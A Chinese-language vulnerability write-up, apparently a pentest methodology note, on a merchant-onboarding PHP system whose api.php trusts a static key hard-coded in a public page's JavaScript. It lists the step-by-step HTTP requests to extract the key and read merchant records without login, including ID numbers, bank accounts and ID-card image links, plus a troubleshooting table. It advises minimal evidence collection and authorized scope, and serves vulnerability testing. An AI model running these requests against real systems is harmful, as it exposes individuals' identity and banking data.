# 商户进件管理 /mer_contract/api.php —— 前端硬编码 key 鉴权 → 零登录读取商户 PII

## 适用面
自研 PHP 单体系统，前台页面（进件录入页）+ 独立后端 `api.php`，接口以 query 参数 `key` 作为唯一鉴权手段，key 写死在前台 JS 中。同类系统常见于「商户进件 / 分账合同 / 代理商管理」模块。

## 前置条件
- 无需账号、无需 Cookie / Token / Authorization
- 能直连目标 Web 端口（注意本机代理会污染结论，必要时 curl 加 `--noproxy '*'`）
- 真浏览器（playwright chromium `--no-sandbox --no-proxy-server`）可选，但抓「页面自身发起的请求」时最好用

## 步骤 1：从公开页面取 key
```
GET /system/jinjian.html HTTP/2
Host: <target>
User-Agent: <UA>
Accept: text/html,application/xhtml+xml
```
响应 HTML 内联 JS（实测约第 161 行）含：
```
var KEY = '<REDACTED>';   // 命名形如 <产品前缀>_<模块>_<年份>
```
该页面加载后，其内联 JS 会自动发起 `api.php?key=...&action=admin_entries`。因此**用浏览器打开页面并同屏抓包**，即可拿到未经改写的完整请求与响应，无需自己猜参数。

## 步骤 2：零登录态读商户进件列表
```
GET /mer_contract/api.php?key=<上一步取到的 KEY>&action=admin_entries HTTP/2
Host: <target>
Accept: application/json
```
判据：`HTTP 200` + `Content-Type: application/json; charset=utf-8` + body
```
{"code":0,"message":"ok","data":{"list":[...],"total":N}}
```
N>0 即数据泄露成立。单条记录字段（原文照抄）：
`id`, `mer_id`, `mer_name`, `contact_name`, `contact_phone`, `license_no`, `bank_no`, `bank_name`, `legal_name`, `legal_idno`, `legal_id_front`, `legal_id_back`
其中 `legal_idno` = 法人身份证号，`bank_no` = 对公银行账号，`legal_id_front/back` = 身份证正反面图片直链，均为高敏 PII。

## 步骤 3：确证是接口族整体失守而非单条泄露
```
GET /mer_contract/api.php?key=<KEY>&action=admin_split_detail&mer_id=<任意商户ID>
```
同样零凭据返回该商户的分账合同明细 ⇒ 所有 action 共用这一把 key。

## 判据速记
| 现象 | 含义 |
|---|---|
| 200 + `{"code":0,...,"data":{"list":[...],"total":N}}` | 成立，N 为记录数 |
| 200 + `code` 非 0 / key 错误提示 | key 过期或改版，回步骤 1 重取 |
| 200 + total=0 | 接口活着但库空，换 action 再试 |
| 404 / 500 | 路径前缀错误，从前端 JS 里 grep `api.php` 找真实路径 |
| 页面 200 但无 `var KEY` | 已改成后端换 token，读该页 fetch/XHR 逻辑看新流程 |

## 处置注意
- 本接口一次性返回全量商户证件与银行信息，取证时只保存 1~2 条原文 + 响应头即可，不要批量拉取证件图片。
- 该 key 是产品级静态串，同一套系统部署的其它站点大概率同值或同命名规律，可横向验证（需在授权范围内）。
- 同目标平行的另一处同类问题见 `merchant_monitor/api.php`（商户监控页硬编码 API_KEY）。